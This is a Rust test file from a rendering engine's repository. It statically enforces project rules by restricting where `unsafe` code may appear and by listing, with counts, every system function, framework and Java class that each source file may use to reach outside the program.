//! Rules of CLAUDE.md that can be proven from the repository alone, without
//! running the engine: where `unsafe` may appear (rule 8), where the program may
//! reach outside of itself (rule 9), what a manifest may depend on (rule 1), what
//! is done on machines of others, and that a part that is off is not in the GPU
//! program, whatever the driver does (rule 6).
#![forbid(unsafe_code)]

use atlas_engine::shaders_gen::{ENLARGE_FRAG, ENLARGE_VERT};
use atlas_frame::{Features, OutputMode};
use atlas_globe::shaders_gen::{AIR_TABLE_FRAG, AIR_TABLE_VERT, GLOBE_FRAG, GLOBE_VERT};
use atlas_globe::{MAX_TIER, pipeline_key};
use atlas_ground::shaders_gen::{GROUND_FRAG, GROUND_VERT};
use atlas_houses::shaders_gen::{HOUSE_FRAG, HOUSE_VERT};
use atlas_land::shaders_gen::{COVER_FRAG, COVER_VERT, LAND_VERT, LINE_FRAG, LINE_VERT};
use atlas_names::shaders_gen::{NAME_FRAG, NAME_VERT};
use e2e::panel_gen::{PANEL_FRAG, PANEL_VERT};
use e2e::probe_gen::{PROBE_FRAG, PROBE_VERT, WALL_FRAG, WALL_VERT};
use e2e::source::{Kind, Token, attribute, files, group_end, is_crate_root, lex, package_dirs, parent, place, root};
use e2e::spirv::{Module, Reachable, glsl};
use std::collections::{BTreeMap, BTreeSet};
use std::path::Path;

fn read(root: &Path, file: &str) -> String {
    std::fs::read_to_string(root.join(file)).unwrap_or_else(|e| panic!("{file}: {e}"))
}

// ---------------------------------------------------------------- rule 8 --

/// The packages that may contain `unsafe`: CLAUDE.md rule 8. Adding one here
/// is a change of that rule.
const UNSAFE_PACKAGES: &[&str] = &[
    "crates/atlas_sys",
    "crates/atlas_vk",
    "crates/atlas_gpu",
    "crates/atlas_engine",
    "crates/atlas_measure",
    "crates/atlas_window",
    "crates/atlas_android",
];

/// Files of other packages that contain it, and how often. The system starts a program by a function
/// with C's name and C's types: that is where the program begins, and nothing else is in there. (The
/// other one is a program for tests that begins in the same way.)
const UNSAFE_FILES: &[(&str, usize)] = &[("crates/atlas_app/src/bin/atlas.rs", 4), ("tests/ends/src/main.rs", 4)];

/// What is wrong with one source file of a fenced package.
fn fence_problems(file: &str, text: &str, is_root: bool) -> Vec<String> {
    let tokens = lex(text).unwrap_or_else(|e| panic!("{file}: {e}"));
    let mut out: Vec<String> = tokens
        .iter()
        .filter(|t| t.is("unsafe"))
        .map(|t| format!("{file}:{}: `unsafe` in a crate that may not contain it", t.line))
        .collect();
    // The attribute protects what the compiler sees; it has to come before the
    // first item, where it covers the whole crate.
    let (mut i, mut forbidden) = (0, false);
    while let Some(a) = attribute(&tokens, i).unwrap_or_else(|e| panic!("{file}: {e}")).filter(|a| a.inner) {
        forbidden |= a.is("forbid") && a.mentions("unsafe_code");
        i = a.end;
    }
    if is_root && !forbidden {
        out.push(format!("{file}: this crate root lacks `#![forbid(unsafe_code)]`"));
    }
    out
}

/// Macros of a crate that may contain `unsafe` which carry it out of there: an
/// exported macro is expanded in the crate that uses it, where neither
/// `forbid(unsafe_code)` nor the check above sees it.
fn unsafe_exports(file: &str, text: &str) -> Vec<String> {
    let tokens = lex(text).unwrap_or_else(|e| panic!("{file}: {e}"));
    let mut out = Vec::new();
    for i in 0..tokens.len() {
        let Some(a) = attribute(&tokens, i).unwrap_or_else(|e| panic!("{file}: {e}")) else { continue };
        if !a.mentions("macro_export") {
            continue;
        }
        let Some(open) = (a.end..tokens.len()).find(|&k| tokens[k].is("{") || tokens[k].is("(")) else { continue };
        let end = group_end(&tokens, open).unwrap_or_else(|e| panic!("{file}: {e}"));
        if tokens[open..end].iter().any(|t| t.is("unsafe")) {
            out.push(format!("{file}:{}: an exported macro contains `unsafe`", tokens[i].line));
        }
    }
    out
}

#[test]
fn e2e_no_macro_carries_unsafe_over_the_fence() {
    let carried = "#[macro_export]\nmacro_rules! peek { ($p:expr) => { unsafe { *$p } } }";
    assert_eq!(unsafe_exports("f", carried), ["f:1: an exported macro contains `unsafe`"]);
    for harmless in [
        "macro_rules! peek { ($p:expr) => { unsafe { *$p } } }",
        "#[macro_export]\nmacro_rules! twice { ($p:expr) => { $p + $p } }\nfn f() { unsafe { g() } }",
        "// #[macro_export]\nmacro_rules! peek { ($p:expr) => { unsafe { *$p } } }",
    ] {
        assert_eq!(unsafe_exports("f", harmless), [""; 0], "{harmless}");
    }
    let root = root();
    let mut problems = Vec::new();
    for file in files(&root, &|f| f.ends_with(".rs")) {
        problems.extend(unsafe_exports(&file, &read(&root, &file)));
    }
    assert!(problems.is_empty(), "CLAUDE.md rule 8:\n  {}", problems.join("\n  "));
}

#[test]
fn e2e_unsafe_is_fenced() {
    // The check itself first.
    let fence = "//! Doc.\n#![allow(dead_code)]\n#![forbid(unsafe_code)]\n";
    assert_eq!(fence_problems("f", &format!("{fence}// unsafe\nconst S: &str = \"unsafe {{\";"), true), [""; 0]);
    assert_eq!(fence_problems("f", "mod a;", false), [""; 0]);
    for lacking in [
        "mod a;",
        "// #![forbid(unsafe_code)]",
        "#![deny(unsafe_code)]",
        "mod a { #![forbid(unsafe_code)] }",
        "#[forbid(unsafe_code)] mod a;",
    ] {
        assert_eq!(fence_problems("f", lacking, true), ["f: this crate root lacks `#![forbid(unsafe_code)]`"], "{lacking}");
    }
    for hidden in [
        "fn f() {\n unsafe { g() } }",
        "#[cfg(target_os = \"android\")]\nunsafe extern \"C\" {}",
        "macro_rules! m { () => {\nunsafe { } } }",
    ] {
        assert_eq!(fence_problems("f", hidden, false).len(), 1, "{hidden}");
    }

    let root = root();
    let all = files(&root, &|_| true);
    let packages = package_dirs(&root, &all);
    assert!(packages.len() >= 12, "package discovery is broken: {packages:?}");
    for p in UNSAFE_PACKAGES {
        assert!(packages.iter().any(|d| d == p), "{p} may contain `unsafe`, but there is no such package");
    }
    let (mut problems, mut roots, mut excepted) = (Vec::new(), 0, 0);
    for file in all.iter().filter(|f| f.ends_with(".rs")) {
        // The innermost package owns the file. One that belongs to none is
        // held to the rule as well.
        let owner = packages.iter().filter(|d| file.starts_with(&format!("{d}/"))).max_by_key(|d| d.len());
        if owner.is_some_and(|d| UNSAFE_PACKAGES.contains(&d.as_str())) {
            continue;
        }
        if let Some((_, times)) = UNSAFE_FILES.iter().find(|(known, _)| known == file) {
            let found = lex(&read(&root, file)).unwrap().iter().filter(|t| t.is("unsafe")).count();
            assert_eq!(found, *times, "{file}: how often it says `unsafe`");
            excepted += 1;
            continue;
        }
        let is_root = owner.is_some_and(|d| is_crate_root(d, file, &read(&root, &format!("{d}/Cargo.toml"))));
        roots += usize::from(is_root);
        problems.extend(fence_problems(file, &read(&root, file), is_root));
    }
    assert!(roots >= 15, "crate root discovery is broken: {roots} roots");
    assert_eq!(excepted, UNSAFE_FILES.len(), "a file that may contain `unsafe` is not there");
    assert!(problems.is_empty(), "CLAUDE.md rule 8:\n  {}", problems.join("\n  "));
}

/// The rule says in words who may, and the lists above are what is looked at. Both name the same: a rule that speaks of what will
/// be there one day lets in whatever comes, and one that somebody forgot to change says what is not so.
#[test]
fn e2e_rule_8_names_whoever_may_be_unsafe() {
    // What stands between backquotes, but for the words that the rule is about.
    let named = |rules: &str| -> BTreeSet<String> {
        let from = rules.find("\n8. **").expect("there is no rule 8");
        let long = rules[from..].find("\n9. **").expect("there is no rule 9");
        let words = rules[from..from + long].split('`').skip(1).step_by(2);
        words.filter(|w| !["unsafe", "#![forbid(unsafe_code)]"].contains(w)).map(str::to_string).collect()
    };
    let text = "\n7. `a`\n8. **`unsafe` is fenced.** Only `b` and `c/d.rs`, else\n   `#![forbid(unsafe_code)]`.\n9. **`e`";
    assert_eq!(named(text), BTreeSet::from(["b".to_string(), "c/d.rs".to_string()]));

    let packages = UNSAFE_PACKAGES.iter().map(|p| p.strip_prefix("crates/").unwrap_or(p));
    let looked_at: BTreeSet<String> = packages.chain(UNSAFE_FILES.iter().map(|(file, _)| *file)).map(str::to_string).collect();
    assert_eq!(named(&read(&root(), "CLAUDE.md")), looked_at, "CLAUDE.md rule 8: whom it names, and who is let in");
}

// ---------------------------------------------------------------- rule 9 --

/// Every place where the shipped program reaches outside of itself, what it
/// reaches for, and how often the file says so: functions of the system, the
/// libraries they come from, and classes of Objective-C; what `atlas_sys` makes of
/// them for the rest of the program, which is files, and how the program was started;
/// and Rust's standard library, which is not in what ships: only what is there for
/// tests may name it. Whoever adds one here, or one more use of it, says why. Data of
/// foreign origin has one way in, `atlas_gate`, which works on bytes in memory and
/// reaches for nothing.
///
/// This notices what is written out of habit or for convenience. It does not see
/// what is only known when the program runs: the functions that `dlsym` is asked
/// for (Vulkan's; `docs/parts/vk.md` says from which library), and what the
/// classes do for whoever sends them a message. Nor does it see through a macro
/// that was made to hide something. That the program prints, and asks for the
/// time, is not listed.
const REACHES: &[(&str, &[(&str, usize)])] = &[
    // Where Android begins it: two names that Rust's own libraries want to be there, and that are not to
    // be seen from outside. (Debug builds have the standard library here, too.)
    ("crates/atlas_android/src/lib.rs", &[("global_asm!", 1), ("std", 1)]),
    // Where the program begins, and where it ends when it fails. (Debug builds have the standard
    // library: they are linked for unwinding, which nothing else has.)
    ("crates/atlas_app/src/bin/atlas.rs", &[("atlas_sys::fail", 1), ("atlas_sys::start", 1), ("global_asm!", 1), ("std", 1)]),
    // What covers the ground (`--cover`): the file stays open, and a thread reads what comes into view and hands it to the gate.
    ("crates/atlas_app/src/cover.rs", &[("atlas_sys::File", 1), ("atlas_sys::Thread", 1)]),
    // The script that plays the user in the window's tests (`--script`). It is trusted as the command line is:
    // its `capture` writes a picture wherever it says, by the way that `--out` goes, too (below).
    ("crates/atlas_app/src/fly.rs", &[("atlas_sys::read_file", 1)]),
    // Whether there is finer ground in the package, which only the debug one looks for.
    ("crates/atlas_app/src/ground.rs", &[("a file of the package", 1)]),
    // An answer with the Kp index that the user has fetched and named (`--kp`), through the gate.
    ("crates/atlas_app/src/kp.rs", &[("atlas_sys::read_file", 1)]),
    // The files with the land, with what is on it, with names, with the stars and with the heights of the ground,
    // which go through the gate. (Whether one is there is asked of the program's own only.) Where the program comes
    // in a package, that has them.
    ("crates/atlas_app/src/land.rs", &[("Path::is_file", 1), ("a file of the package", 2), ("atlas_sys::read_file", 1)]),
    // The arguments, `ATLAS_VK_LIB` and whether this is a bundle; the picture the user asked for
    // (`--out`, or `capture` in a script).
    (
        "crates/atlas_app/src/lib.rs",
        &[("atlas_sys::args", 1), ("atlas_sys::program_file", 1), ("atlas_sys::variable", 1), ("atlas_sys::write_file", 1)],
    ),
    // Where the user's folder is, and a folder of the program's own in it. That is for `--live` only.
    // On a phone whose program can use the internet also what somebody has chosen there: a file that is read, written and taken away.
    (
        "crates/atlas_app/src/live.rs",
        &[("atlas_sys::keep_file", 1), ("atlas_sys::make_folder", 1), ("atlas_sys::read_file", 1), ("atlas_sys::variable", 1)],
    ),
    // The Earth in one file (`--world`): it stays open, and a thread reads what comes into view and hands it to the gate.
    ("crates/atlas_app/src/world.rs", &[("atlas_sys::File", 1), ("atlas_sys::Thread", 1)]),
    // Whether this is a bundle, which has its own driver. (`std` is in test builds only here
    // and below, with `trace` and with the table for the comparison with Vulkan's headers.)
    ("crates/atlas_gpu/src/lib.rs", &[("atlas_sys::program_file", 1), ("std", 2)]),
    // The thread that asks others, and what is kept of that on the disk, which goes through the gate...
    ("crates/atlas_live/src/lib.rs", &[("atlas_sys::Thread", 1)]),
    ("crates/atlas_live/src/rounds.rs", &[("atlas_sys::Alone", 1), ("atlas_sys::read_file", 1), ("atlas_sys::replace_file", 1)]),
    // ...and the one place from which something is sent to somebody. What that is, is looked at below
    // (`e2e_one_place_sends_and_only_what_may_be_asked`).
    (WIRE, &[("atlas_sys::NoAnswer", 2), ("atlas_sys::https", 1), ("atlas_sys::java", 2)]),
    // The functions are in a list of their own, below.
    (
        SYSTEM,
        &[
            ("cfg_attr(not(target_os=\"android\"),link_name=\"__errno_location\")", 1),
            ("cfg_attr(all(target_pointer_width=\"32\",not(target_env=\"musl\")),link_name=\"lseek64\")", 1),
            ("cfg_attr(all(target_pointer_width=\"32\",not(target_env=\"musl\")),link_name=\"open64\")", 1),
            ("cfg_attr(all(target_pointer_width=\"32\",not(target_env=\"musl\")),link_name=\"pread64\")", 1),
            ("cfg_attr(all(target_pointer_width=\"32\",not(target_env=\"musl\")),link_name=\"stat64\")", 1),
            ("cfg_attr(target_arch=\"x86_64\",link_name=\"stat$INODE64\")", 1),
            ("cfg_attr(target_env=\"gnu\",link(name=\"pthread\"))", 1),
            ("cfg_attr(target_env=\"gnu\",link_name=\"__xpg_strerror_r\")", 1),
            ("cfg_attr(target_os=\"android\",link_name=\"__errno\")", 1),
            ("link(name=\"CoreFoundation\",kind=\"framework\")", 1),
            ("link(name=\"Network\",kind=\"framework\")", 1),
            ("link(name=\"Security\",kind=\"framework\")", 1),
            ("link(name=\"System\")", 2),
            ("link(name=\"c\")", 1),
            ("link(name=\"m\")", 1),
            ("link_name=\"__error\"", 1),
            ("link_name=\"pthread_cond_timedwait_relative_np\"", 1),
            ("malloc", 1),
        ],
    ),
    // Where that question is answered.
    ("crates/atlas_sys/src/file.rs", &[("Path::is_file", 1)]),
    // A real Java for a test, which looks for its library itself. (Nothing that ships has it: it comes with the table for the
    // comparison with the NDK's headers.)
    ("crates/atlas_sys/src/java/begin.rs", &[("_exit", 2), ("dlopen", 2), ("dlsym", 2)]),
    // A phone's connection, in the package that may use the internet and in no other: it is Java's, and these are its parts.
    (NAMES_OF_JAVA, CONNECTION_IN_JAVA),
    // Where all memory comes from. (That `malloc` is looked for outside of the file above is for what one
    // activity leaves to the next, below.)
    ("crates/atlas_sys/src/memory.rs", &[("malloc", 1)]),
    ("crates/atlas_vk/src/lib.rs", &[("std", 1)]),
    // Declared and used once each, like most functions below.
    ("crates/atlas_vk/src/loader.rs", &[("cfg_attr(not(target_vendor=\"apple\"),link(name=\"dl\"))", 1), ("dlopen", 2), ("dlsym", 2)]),
    ("crates/atlas_vk/src/trace.rs", &[("std", 1)]),
    ("crates/atlas_vk/src/trace/android.rs", &[("std", 3)]),
    // What a test has the driver say, how long it has it think, and both in a program that it starts (`ATLAS_ANSWERS`), as well
    // as who has made the GPU there (`ATLAS_VENDOR`).
    ("crates/atlas_vk/src/trace/answers.rs", &[("std", 4), ("std::env", 2)]),
    ("crates/atlas_vk/src/trace/costs.rs", &[("std", 1)]),
    ("crates/atlas_vk/src/trace/journal.rs", &[("std", 1)]),
    ("crates/atlas_vk/src/trace/order.rs", &[("std", 1)]),
    // On Android, in the debug package only: the log of each start, in a folder that nobody else sees, what is written
    // there when a thread has crashed, the one program that is started, which says what the system's log has of it, and all
    // of that put together in a file that Java makes when somebody asks for it...
    ("crates/atlas_window/src/android/debug/crash.rs", CRASH_ON_ANDROID),
    ("crates/atlas_window/src/android/debug/ended.rs", &[("atlas_sys::java", 1)]),
    (
        "crates/atlas_window/src/android/debug/export.rs",
        &[("Path::is_file", 3), ("atlas_sys::File", 1), ("atlas_sys::java", 1), ("atlas_sys::remove_file", 1), ("atlas_sys::write_to", 1)],
    ),
    // (Whether this Android says how hot it is.)
    ("crates/atlas_window/src/android/debug/heat.rs", &[("dlsym", 1)]),
    ("crates/atlas_window/src/android/debug/java.rs", &[("atlas_sys::java", 3)]),
    (
        "crates/atlas_window/src/android/debug/kept.rs",
        &[
            ("atlas_sys::File", 1),
            ("atlas_sys::Growing", 1),
            ("atlas_sys::remove_file", 1),
            ("atlas_sys::rename_file", 1),
            ("getpid", 2),
            ("localtime_r", 2),
        ],
    ),
    // (A page that is painted without the GPU, for it may be what the last start has failed with. Whether it has failed says a
    // file that every start leaves.)
    (
        "crates/atlas_window/src/android/debug/paint.rs",
        &[("ANativeWindow_lock", 1), ("ANativeWindow_setBuffersGeometry", 2), ("ANativeWindow_unlockAndPost", 1)],
    ),
    (
        "crates/atlas_window/src/android/debug/starts.rs",
        &[("atlas_sys::File", 1), ("atlas_sys::Growing", 1), ("atlas_sys::remove_file", 1)],
    ),
    ("crates/atlas_window/src/android/debug/system_log.rs", READER_ON_ANDROID),
    // ...and in all: what is in the package...
    ("crates/atlas_window/src/android/files.rs", &[("AAssetManager_open", 1), ("AAsset_close", 1), ("AAsset_read", 1)]),
    // ...fingers and keys, as they come...
    ("crates/atlas_window/src/android/input.rs", INPUT_OF_ANDROID),
    // ...and the activity, its window, its density, the log, the one property of the system that has
    // the options of the program, and memory for what one activity leaves to the next: Android gives
    // that back itself, so it has to be from there. (`asm!`: a crash that somebody asks for, in the
    // debug package only.)
    ("crates/atlas_window/src/android/mod.rs", ACTIVITY_OF_ANDROID),
    // All of the same once more, played for tests. (No other build has it, and none has the standard
    // library.)
    ("crates/atlas_window/src/android/stand_in.rs", STAND_IN),
    (
        "crates/atlas_window/src/android/stand_in/debug.rs",
        &[
            ("ANativeWindow_lock", 1),
            ("ANativeWindow_setBuffersGeometry", 1),
            ("ANativeWindow_unlockAndPost", 1),
            ("Path::metadata", 2),
            ("Path::read_dir", 1),
            ("getpid", 1),
            ("gettid", 1),
            ("kill", 1),
            ("localtime_r", 1),
            ("nanosleep", 1),
            ("posix_spawn", 1),
            ("posix_spawn_file_actions_adddup2", 1),
            ("posix_spawn_file_actions_addopen", 1),
            ("posix_spawn_file_actions_destroy", 1),
            ("posix_spawn_file_actions_init", 1),
            ("sigaction", 1),
            ("std", 7),
            ("std::fs", 4),
            ("syscall", 1),
            ("waitpid", 1),
        ],
    ),
    // (What a thread is called there is what it is called here.)
    (
        "crates/atlas_window/src/android/stand_in/java.rs",
        &[
            ("Path::metadata", 1),
            ("atlas_sys::java", 1),
            ("link_name=\"pthread_self\"", 1),
            ("pthread_getname_np", 2),
            ("std", 6),
            ("std::fs", 2),
            ("this_thread", 2),
        ],
    ),
    ("crates/atlas_window/src/android/stand_in/server.rs", &[("std", 2)]),
    ("crates/atlas_window/src/lib.rs", &[("std", 1)]),
    // A window, its events, and the layer that is drawn to.
    (
        "crates/atlas_window/src/macos/mod.rs",
        &[
            ("CAMetalLayer", 1),
            ("NSApplication", 1),
            ("NSDate", 2),
            ("NSDefaultRunLoopMode", 3),
            ("NSEvent", 2),
            ("NSString", 1),
            ("NSWindow", 1),
            ("link(name=\"AppKit\",kind=\"framework\")", 1),
            ("link(name=\"QuartzCore\",kind=\"framework\")", 1),
            ("pthread_main_np", 2),
        ],
    ),
    // The runtime of Objective-C. (The three that look at a method are in debug
    // builds only: `docs/parts/window.md`.)
    (
        "crates/atlas_window/src/macos/objc.rs",
        &[
            ("NSObject", 2),
            ("class_getInstanceMethod", 2),
            ("link(name=\"objc\")", 1),
            ("method_getTypeEncoding", 2),
            ("objc_autoreleasePoolPop", 2),
            ("objc_autoreleasePoolPush", 2),
            ("objc_getClass", 2),
            ("objc_msgSend", 2),
            ("objc_release", 2),
            ("objc_retain", 3),
            ("object_getClass", 2),
            ("sel_registerName", 2),
        ],
    ),
    // What there is of Android for the program, declared once each.
    ("crates/atlas_window/src/ndk.rs", NDK),
    // The same for the debug package only. (`asm!`: what takes the signature off an address.)
    (
        "crates/atlas_window/src/ndk/debug.rs",
        &[
            ("ANativeWindow_lock", 1),
            ("ANativeWindow_setBuffersGeometry", 1),
            ("ANativeWindow_unlockAndPost", 1),
            ("__ehdr_start", 2),
            ("_end", 2),
            ("asm!", 1),
            ("getpid", 1),
            ("gettid", 1),
            ("kill", 1),
            ("localtime_r", 1),
            ("nanosleep", 1),
            ("posix_spawn", 1),
            ("posix_spawn_file_actions_adddup2", 1),
            ("posix_spawn_file_actions_addopen", 1),
            ("posix_spawn_file_actions_destroy", 1),
            ("posix_spawn_file_actions_init", 1),
            ("sigaction", 1),
            ("syscall", 2),
            ("waitpid", 1),
        ],
    ),
    // And what that asks of Java: a file where others see it, whom to give it to, and why the program has ended.
    ("crates/atlas_window/src/ndk/java.rs", JAVA),
    // (Where there is no Java before the program.)
    ("crates/atlas_window/src/stays.rs", &[("atlas_sys::java", 1)]),
];

/// (All that is asked of them is in `abi/java.txt` as well, and what they are handed is looked at below.)
#[rustfmt::skip]
const CONNECTION_IN_JAVA: &[(&str, usize)] = &[
    ("Java's java/io/IOException", 1), ("Java's java/io/InputStream", 1), ("Java's java/io/OutputStream", 1),
    ("Java's java/lang/SecurityException", 1), ("Java's java/lang/String", 1), ("Java's java/lang/Throwable", 1),
    ("Java's java/net/InetAddress", 1), ("Java's java/net/InetSocketAddress", 1), ("Java's java/net/Proxy", 1),
    ("Java's java/net/Socket", 1), ("Java's java/net/UnknownHostException", 1), ("Java's java/security/cert/CertificateException", 1),
    ("Java's javax/net/ssl/SSLContext", 1), ("Java's javax/net/ssl/SSLException", 1), ("Java's javax/net/ssl/SSLParameters", 1),
    ("Java's javax/net/ssl/SSLSocket", 1), ("Java's javax/net/ssl/SSLSocketFactory", 1),
];

/// (What exactly is in `abi/java.txt`, which is compared with Android's own classes.)
#[rustfmt::skip]
const JAVA: &[(&str, usize)] = &[
    ("Java's android/app/ActivityManager", 1), ("Java's android/app/ApplicationExitInfo", 2),
    ("Java's android/content/ContentResolver", 1), ("Java's android/content/ContentValues", 1), ("Java's android/content/Context", 2),
    ("Java's android/content/Intent", 2), ("Java's android/os/ParcelFileDescriptor", 1), ("Java's android/provider/MediaStore$Downloads", 1),
    ("Java's android/provider/MediaStore$MediaColumns", 1), ("Java's java/lang/Integer", 1), ("Java's java/lang/Throwable", 1),
    ("Java's java/util/List", 1), ("atlas_sys::java", 4),
];

/// (Where in memory whose code is, and the file of this start, are opened before.)
#[rustfmt::skip]
const CRASH_ON_ANDROID: &[(&str, usize)] = &[
    ("atlas_sys::File", 1), ("atlas_sys::Growing", 1), ("getpid", 1), ("gettid", 2), ("nanosleep", 1), ("sigaction", 3), ("syscall", 1),
];

/// (Which one is started, for what, and that it is not waited for longer than two seconds, `debug_system.rs` looks at.)
#[rustfmt::skip]
const READER_ON_ANDROID: &[(&str, usize)] = &[
    ("kill", 1), ("nanosleep", 1), ("posix_spawn", 1), ("posix_spawn_file_actions_adddup2", 1),
    ("posix_spawn_file_actions_addopen", 1), ("posix_spawn_file_actions_destroy", 1), ("posix_spawn_file_actions_init", 1),
    ("waitpid", 2),
];

#[rustfmt::skip]
const INPUT_OF_ANDROID: &[(&str, usize)] = &[
    ("AInputEvent_getSource", 1), ("AInputEvent_getType", 1), ("AInputQueue_finishEvent", 1), ("AInputQueue_getEvent", 1),
    ("AInputQueue_preDispatchEvent", 1), ("AKeyEvent_getAction", 1), ("AKeyEvent_getKeyCode", 1), ("AKeyEvent_getRepeatCount", 1),
    ("AMotionEvent_getAction", 1), ("AMotionEvent_getEventTime", 1), ("AMotionEvent_getPointerCount", 1),
    ("AMotionEvent_getPointerId", 1), ("AMotionEvent_getX", 1), ("AMotionEvent_getY", 1),
];

#[rustfmt::skip]
const ACTIVITY_OF_ANDROID: &[(&str, usize)] = &[
    ("AChoreographer_getInstance", 1), ("AConfiguration_delete", 1), ("AConfiguration_fromAssetManager", 1),
    ("AConfiguration_getDensity", 1), ("AConfiguration_new", 1), ("AInputQueue_attachLooper", 1), ("AInputQueue_detachLooper", 1),
    ("ALooper_forThread", 1), ("ANativeActivity_finish", 3), ("ANativeActivity_setWindowFlags", 2), ("ANativeWindow_acquire", 1),
    ("ANativeWindow_getHeight", 1), ("ANativeWindow_getWidth", 1), ("ANativeWindow_release", 1), ("__android_log_write", 1), ("__system_property_get", 1),
    ("asm!", 2), ("atlas_sys::Thread", 1), ("atlas_sys::fail", 1), ("atlas_sys::java", 2), ("dlsym", 1), ("link(name=\"android\")", 1),
    ("link(name=\"log\")", 1), ("malloc", 1),
];

#[rustfmt::skip]
const STAND_IN: &[(&str, usize)] = &[
    ("AAssetManager_open", 1), ("AAsset_close", 1), ("AAsset_read", 1),
    ("AChoreographer_getInstance", 1), ("AConfiguration_delete", 1), ("AConfiguration_fromAssetManager", 1),
    ("AConfiguration_getDensity", 1), ("AConfiguration_new", 1), ("AInputEvent_getSource", 1), ("AInputEvent_getType", 1),
    ("AInputQueue_attachLooper", 1), ("AInputQueue_detachLooper", 1), ("AInputQueue_finishEvent", 1), ("AInputQueue_getEvent", 1),
    ("AInputQueue_preDispatchEvent", 1), ("AKeyEvent_getAction", 1), ("AKeyEvent_getKeyCode", 1), ("AKeyEvent_getRepeatCount", 1),
    ("ALooper_forThread", 1), ("AMotionEvent_getAction", 1), ("AMotionEvent_getEventTime", 1), ("AMotionEvent_getPointerCount", 1),
    ("AMotionEvent_getPointerId", 1), ("AMotionEvent_getX", 1), ("AMotionEvent_getY", 1), ("ANativeActivity_finish", 1),
    ("ANativeActivity_setWindowFlags", 1), ("ANativeWindow_acquire", 1), ("ANativeWindow_getHeight", 1), ("ANativeWindow_getWidth", 1), ("ANativeWindow_release", 1),
    ("__android_log_write", 1), ("__system_property_get", 1), ("dlsym", 1), ("malloc", 1), ("std", 14), ("std::env", 1),
];

/// (The field `env` of an activity is Java's, not the environment.)
#[rustfmt::skip]
const NDK: &[(&str, usize)] = &[
    ("AAssetManager_open", 1), ("AAsset_close", 1), ("AAsset_read", 1),
    ("AChoreographer_getInstance", 1), ("AConfiguration_delete", 1), ("AConfiguration_fromAssetManager", 1),
    ("AConfiguration_getDensity", 1), ("AConfiguration_new", 1), ("AInputEvent_getSource", 1), ("AInputEvent_getType", 1),
    ("AInputQueue_attachLooper", 1), ("AInputQueue_detachLooper", 1), ("AInputQueue_finishEvent", 1), ("AInputQueue_getEvent", 1),
    ("AInputQueue_preDispatchEvent", 1), ("AKeyEvent_getAction", 1), ("AKeyEvent_getKeyCode", 1), ("AKeyEvent_getRepeatCount", 1),
    ("ALooper_forThread", 1), ("AMotionEvent_getAction", 1), ("AMotionEvent_getEventTime", 1), ("AMotionEvent_getPointerCount", 1),
    ("AMotionEvent_getPointerId", 1), ("AMotionEvent_getX", 1), ("AMotionEvent_getY", 1), ("ANativeActivity_finish", 1),
    ("ANativeActivity_setWindowFlags", 1), ("ANativeWindow_acquire", 1), ("ANativeWindow_getHeight", 1), ("ANativeWindow_getWidth", 1), ("ANativeWindow_release", 1),
    ("__android_log_write", 1), ("__system_property_get", 1), ("dlsym", 1), ("malloc", 1), ("std::env", 1),
];

/// The packages that may ask the system: for everything in general, for Vulkan's driver, for a window.
const ASKING: [&str; 3] = ["crates/atlas_sys/", "crates/atlas_vk/", "crates/atlas_window/"];

/// The file with the functions of the system that are neither Vulkan's nor a window's.
const SYSTEM: &str = "crates/atlas_sys/src/c.rs";

/// These functions. They have names that other things have too, so that they are not looked for in the
/// other files; nobody outside of `atlas_sys` can call them.
const FUNCTIONS: &str = "CFRelease SecTrustEvaluateWithError SecTrustSetNetworkFetchAllowed \
    _NSConcreteStackBlock _NSGetExecutablePath __sincos_stret _nw_content_context_default_message \
    _nw_parameters_configure_protocol_default_configuration abort acos asin atan atan2 calloc ceil clock_gettime \
    close cos dispatch_data_create dispatch_data_create_map dispatch_queue_create dispatch_release errno exp \
    exp2 expm1 fcntl flock floor free fsync getenv hypot log log2 lseek malloc mkdir nw_connection_cancel \
    nw_connection_create nw_connection_receive nw_connection_send nw_connection_set_queue \
    nw_connection_set_state_changed_handler nw_connection_start nw_endpoint_create_host nw_error_get_error_code \
    nw_error_get_error_domain nw_parameters_create_secure_tcp nw_parameters_set_privacy_context \
    nw_privacy_context_create nw_privacy_context_disable_logging nw_privacy_context_flush_cache nw_release \
    nw_tls_copy_sec_protocol_options open posix_memalign pow pread pthread_attr_destroy pthread_attr_init \
    pthread_attr_setstacksize pthread_cond_broadcast pthread_cond_destroy pthread_cond_init \
    pthread_cond_timedwait pthread_cond_wait pthread_condattr_destroy pthread_condattr_init \
    pthread_condattr_setclock pthread_create pthread_detach pthread_getspecific pthread_join pthread_key_create \
    pthread_key_delete pthread_mutex_destroy pthread_mutex_init pthread_mutex_lock pthread_mutex_unlock \
    pthread_mutexattr_destroy pthread_mutexattr_init pthread_mutexattr_settype pthread_self pthread_setname_np \
    pthread_setspecific readlink realloc rename round sec_protocol_options_set_min_tls_protocol_version \
    sec_protocol_options_set_tls_resumption_enabled sec_protocol_options_set_tls_server_name \
    sec_protocol_options_set_tls_tickets_enabled sec_protocol_options_set_verify_block sec_release \
    sec_trust_copy_ref signal sin sincos sqrt stat strerror_r tan unlink write";

/// What `atlas_sys` has for the rest of the program that leads nowhere: numbers, clocks, memory, what
/// is printed, what threads share, and names for things. (A `Thread` is not among them: where one
/// starts is worth knowing.)
#[rustfmt::skip]
const HARMLESS: [&str; 14] = [
    "Error", "ExitCode", "Float", "Guard", "Instant", "Path", "PerThread", "Shared", "System", "eprint", "eprintln", "print", "println",
    "unix_time",
];

/// Modules and functions of the standard library that lead outside.
const MODULES: [&str; 5] = ["env", "fs", "net", "process", "stdin"];

/// What a path is asked about the file it leads to.
const LOOKS: [&str; 10] =
    ["canonicalize", "exists", "is_dir", "is_file", "is_symlink", "metadata", "read_dir", "read_link", "symlink_metadata", "try_exists"];

/// Macros that put a file into the program, or instructions that nobody checks.
const MACROS: [&str; 6] = ["include", "include_bytes", "include_str", "asm", "global_asm", "naked_asm"];

/// The name at a token: `fs` for `r#fs` too, nothing for anything but a word.
fn name_of<'a>(token: Option<&Token<'a>>) -> &'a str {
    token.filter(|t| t.kind == Kind::Word).map_or("", |t| t.text.trim_start_matches("r#"))
}

/// The functions and variables of the system that a file declares. A `$` or a `!`
/// stands for what a macro puts there.
fn system_names(text: &str) -> BTreeSet<String> {
    let tokens = lex(text).unwrap();
    let mut out = BTreeSet::new();
    for (i, _) in tokens.iter().enumerate().filter(|(_, t)| t.is("extern")) {
        // `extern "C" { ... }` or `extern { ... }`, but not `extern "C" fn`.
        let open = i + 1 + usize::from(tokens.get(i + 1).is_some_and(|t| t.kind == Kind::Literal));
        if !tokens.get(open).is_some_and(|t| t.is("{")) {
            continue;
        }
